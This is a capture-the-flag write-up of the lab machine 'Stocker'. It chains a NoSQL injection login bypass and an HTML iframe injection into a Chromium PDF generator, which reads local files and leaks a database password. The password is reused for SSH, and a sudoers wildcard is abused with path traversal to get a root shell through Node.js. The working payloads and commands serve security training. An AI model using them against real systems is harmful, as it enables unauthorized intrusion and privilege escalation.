**Operating system:** Linux
**Difficulty:** Easy

**Vulnerabilities and techniques identified:**

- NoSQL Injection.
- HTML Injection.
- Local file read through Chromium and PDF generation.
- Information disclosure through detailed errors.
- Credential exposure in the source code.
- Password reuse.
- Insecure sudoers configuration.
- Path Traversal.
- Privilege escalation through Node.js code execution as root.

## 1. Reconnaissance

### 1.1. Port scanning

We begin by scanning the target's ports to identify the available services and understand the initial attack surface.

First we use RustScan to detect the open ports:

```
# scan the target's ports
rustscan -a $target --ulimit 5000 -g > scan.txt

# extract the ports found
ports=$(grep -oP '\[\K[^\]]+' scan.txt)
```

Once the ports are identified, we use Nmap to get more detailed information about the services and their versions:

```
nmap -p"$ports" -sSVC -oN scan2.txt $target -vvv
```

**Result:**

```
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    syn-ack ttl 63 nginx 1.18.0 (Ubuntu)
|_http-server-header: nginx/1.18.0 (Ubuntu)
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Did not follow redirect to http://stocker.htb
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

We identify two open services:

- **22/tcp — SSH:** OpenSSH 8.2p1 service.
- **80/tcp — HTTP:** Nginx 1.18.0 web server.

During enumeration we notice that the web server redirects requests to the domain `stocker.htb`. For this reason, we must add the domain to the `/etc/hosts` file.

```
echo '10.129.228.197 stocker.htb' | sudo tee -a /etc/hosts
```

### 1.2. Web service enumeration

Once the domain is configured, we use WhatWeb to identify the technologies present in the application:

```
whatweb http://stocker.htb
```

**Result:**

```
http://stocker.htb [200 OK] Bootstrap, Country[RESERVED][ZZ], HTML5,
HTTPServer[Ubuntu Linux][nginx/1.18.0 (Ubuntu)], IP[10.129.228.197],
Meta-Author[Holger Koenemann], MetaGenerator[Eleventy v2.0.0],
Script, Title[Stock - Coming Soon!], nginx[1.18.0]
```

The main page shows a presentation site for a furniture shop. We find no functionality that lets us interact directly with the application, so we continue enumerating content and subdomains.

#### 1.2.1. Web fuzzing

We use FFUF to discover directories and resources not shown directly on the main page:

```
ffuf -c -ic -u http://stocker.htb/FUZZ \
-w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
-H "User-Agent: Mozilla/5.0"
```

**Relevant results:**

```
js                      [Status: 301]
css                     [Status: 301]
img                     [Status: 301]
fonts                   [Status: 301]
```

The results mainly correspond to directories used to store the page's static resources, such as stylesheets, images and JavaScript files.

We find no additional routes providing an interesting attack surface, so we continue enumerating possible subdomains.

#### 1.2.2. Subdomain enumeration

We use FFUF to perform Virtual Host Fuzzing. This technique consists of modifying the `Host` header of the HTTP requests to discover other sites hosted on the same server.

```
ffuf -c -ic -u http://10.129.228.197 \
-H 'Host: FUZZ.stocker.htb' \
-ac \
-w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
```

**Result:**

```
dev                     [Status: 302]
```

We find a subdomain called `dev.stocker.htb`, which responds with an HTTP 302 redirect.

We add it to the `/etc/hosts` file:

```
sudo sed -i 's/stocker.htb/stocker.htb dev.stocker.htb/' /etc/hosts
```

Accessing `http://dev.stocker.htb`, we find a login panel that lets us continue enumerating the application.

## 2. Exploitation

### 2.1. Identifying NoSQL Injection

When accessing the `dev.stocker.htb` subdomain, we find an authentication form.

Initially we tried different SQL injection techniques and possible methods to bypass the login, but we did not manage to get in.

For this reason, we intercept the request with Burp Suite to analyse how the credentials are sent to the server.

We observe that the application uses an authentication request and we decide to modify the `Content-Type` header to check whether the server accepts data in JSON format.

<img src="/budahacksecurity/uploads/md_images/stocker/stocker-1.png" style="max-width:100%; border-radius:8px;">

By changing the request format, we confirm that the server processes JSON content. This lets us try operators typical of MongoDB in the authentication fields.

The application uses Node.js and later, when analysing the source code, we identify that it works with MongoDB through Mongoose.

We try the following payload:

```
{
    "username": {
        "$ne": null
    },
    "password": {
        "$ne": null
    }
}
```

The `$ne` operator means *not equal*. In MongoDB it allows a comparison where a field's value is different from the one specified.

By sending JSON objects instead of text strings, we can try to alter the query the application runs and check whether there is insufficient validation of the received data.

**Result:**

<img src="/budahacksecurity/uploads/md_images/stocker/stocker-2.png" style="max-width:100%; border-radius:8px;">

Authentication succeeds and we get into the application panel.

This confirms that the form is vulnerable to NoSQL Injection, because the values sent by the user can end up being used as query operators in MongoDB.

### 2.2. Enumerating the application

After passing the login, we are redirected to the shop section, where we can browse different products and add them to our cart.

<img src="/budahacksecurity/uploads/md_images/stocker/stocker-3.png" style="max-width:100%; border-radius:8px;">

When selecting products and generating an order, we observe that the application creates a PDF document containing the purchase details.

This functionality is interesting because the document is generated dynamically from the data we send to the application.

<img src="/budahacksecurity/uploads/md_images/stocker/stocker-4.png" style="max-width:100%; border-radius:8px;">

Before trying to manipulate the document's content, we download the PDF and examine its metadata with ExifTool:

```
exiftool 6b31c801a37162398e5a5359.pdf
```

**Result (excerpt):**

```
Creator                         : Chromium
Producer                        : Skia/PDF m108
```

The metadata shows the document was generated using Chromium and Skia/PDF.

This gives us an important hint: the application probably uses a Chromium browser to interpret HTML content and then convert it into a PDF document.

If the data entered by the user is incorporated into the HTML without proper sanitisation, we could inject HTML tags that are interpreted by the browser while generating the document.

### 2.3. HTML Injection and local file read

We intercept the request that processes orders with Burp Suite:

```
POST /api/order HTTP/1.1
Host: dev.stocker.htb
Content-Type: application/json
```

Analysing the JSON body we find different properties associated with the products. Among them the `title` field stands out, whose content ends up being part of the information shown in the PDF.

<img src="/budahacksecurity/uploads/md_images/stocker/stocker-5.png" style="max-width:100%; border-radius:8px;">

Our hypothesis is that we can modify the `title` value to introduce HTML and check whether the browser interprets it when generating the document.

To test this, we use an iframe. An iframe is an HTML tag that lets us embed another document or resource inside a page. In this case, we can use it to try to load local files through the `file://` scheme.

The idea is that Chromium, when processing the order's HTML, tries to load the local resource and renders it inside the PDF.

We use the following test:

```
<iframe src="file:///etc/passwd" width="1000" height="1000"></iframe>
```

When introducing this content in the `title` field, we get the `/etc/passwd` file to appear inside the generated PDF.

<img src="/budahacksecurity/uploads/md_images/stocker/stocker-6.png" style="max-width:100%; border-radius:8px;">

This confirms the application has an HTML Injection vulnerability that, in the context of the PDF generator, allows reading local files from the server.

The cause is that user-controlled content is incorporated into the HTML without proper handling, letting Chromium interpret the injected HTML tags.

### 2.4. Information disclosure and reading the source code

After confirming the local file read, we need to identify where the application's source code is located and how the PDF generation is implemented.

To get more information, we trigger a syntax error in a request sent to the server.

<img src="/budahacksecurity/uploads/md_images/stocker/stocker-7.png" style="max-width:100%; border-radius:8px;">

The response contains internal application information, including Node.js dependency paths:

```
/var/www/dev/node_modules/body-parser/lib/types/json.js
/var/www/dev/node_modules/raw-body/index.js
```

This information reveals that the application and its dependencies are under `/var/www/dev`.

In addition, the error shows internal information about the HTTP request processing, which constitutes information disclosure through detailed error messages.

With this information, we try to read the application's main file:

```
file:///var/www/dev/index.js
```

To view it inside the PDF, we inject the following HTML in the `title` field:

```
{
"title": "<div style='width:100%; overflow:visible;'><iframe id='source' src='file:///var/www/dev/index.js' style='width:1000px;height:1000px;border:none;'></iframe></div>"
}
```

<img src="/budahacksecurity/uploads/md_images/stocker/stocker-8.png" style="max-width:100%; border-radius:8px;">

We manage to recover part of the `index.js` source code, where we find the MongoDB connection configuration:

```
const dbURI = "mongodb://dev:IHeardPassphrasesArePrettySecure@localhost/dev?authSource=admin&w=1";
```

This connection string contains sensitive information:

- MongoDB user: `dev`.
- Password: `IHeardPassphrasesArePrettySecure`.
- Database: `dev`.
- Server: `localhost`.

The exposure of these credentials gives us a possible way into the system.

### 2.5. Initial access through SSH

With the credentials found in the source code, we test whether there is password reuse between the machine's services.

We try to authenticate over SSH using the user `angoose` and the obtained password:

```
ssh angoose@stocker.htb
```

Authentication succeeds, which confirms the credentials are reused between the database and system access.

This way we get initial access to the machine as the user `angoose`.

## 3. Post-exploitation

Once inside the system, we start enumerating the current user's permissions to identify possible privilege escalation paths.

### 3.1. Enumerating sudo permissions

We run:

```
sudo -l
```

**Result:**

```
User angoose may run the following commands on stocker:
    (ALL) /usr/bin/node /usr/local/scripts/*.js
```

We observe that the user `angoose` can run Node.js with the privileges of any user, including `root`, over JavaScript files matching the pattern:

```
/usr/local/scripts/*.js
```

This configuration is interesting because it uses a wildcard (`*`) to define which files the user can run.

The problem is that this wildcard can also match directory separators (`/`). Therefore, it does not necessarily restrict execution to files located directly inside `/usr/local/scripts/`.

This opens the possibility of using directory traversal sequences (`../`) to reach JavaScript files located outside the authorised directory.

### 3.2. Checking files and permissions

First we enumerate the directory's content:

```
ls -la /usr/local/scripts/
```

All files belong to `root:root` and we do not have read permission over them as the `angoose` user. The directories also belong to root and do not allow writing by our user. Therefore, we cannot directly modify the existing scripts.

However, we do not need to modify those files to abuse the sudo rule.

### 3.3. Wildcard exploitation through Path Traversal

To check whether we can run a JavaScript file outside the allowed directory, we create a test file in our home directory.

```
cat > /home/angoose/test.js << 'EOF'
console.log("Node.js ran correctly");
EOF
```

Now we must build a path that starts from `/usr/local/scripts/` and uses `../` to leave that directory.

The path used is:

```
/usr/local/scripts/../../../home/angoose/test.js
```

We can verify it with:

```
realpath /usr/local/scripts/../../../home/angoose/test.js
# /home/angoose/test.js
```

This shows we can use directory traversal to reach our file outside `/usr/local/scripts/`.

Now we run the file through the sudo rule. To check the privileges with which Node.js runs, we modify the content of `test.js`:

```
console.log("UID:", process.getuid());
console.log("EUID:", process.geteuid());
```

**Result:**

```
UID: 0
EUID: 0
```

We have confirmed that we can run JavaScript code controlled by us with root privileges!

The cause is that the wildcard in the sudoers rule allows the path with `../../../` to match the authorised pattern.

### 3.4. Getting a shell as root

Once code execution as root is confirmed, we can use Node.js's `child_process` module to start an interactive shell.

We modify our `test.js` file:

```
const { spawn } = require('child_process');

const shell = spawn('/bin/bash', ['-p'], {
    stdio: 'inherit'
});

shell.on('exit', (code) => {
    process.exit(code);
});
```

Explanation of the code:

- `child_process`: Node.js native module that lets us create external processes.
- `spawn()`: starts a new process.
- `/bin/bash`: indicates we want to start a Bash shell.
- `-p`: keeps the process's effective privileges.
- `stdio: 'inherit'`: shares the current terminal's input, output and errors, letting us interact with the shell.

Finally, we run our file again using the sudo rule:

```
sudo /usr/bin/node /usr/local/scripts/../../../home/angoose/test.js
```

<img src="/budahacksecurity/uploads/md_images/stocker/stocker-9.png" style="max-width:100%; border-radius:8px;">

This way we obtain a shell as root and can read the root flag, completing the Stocker machine.
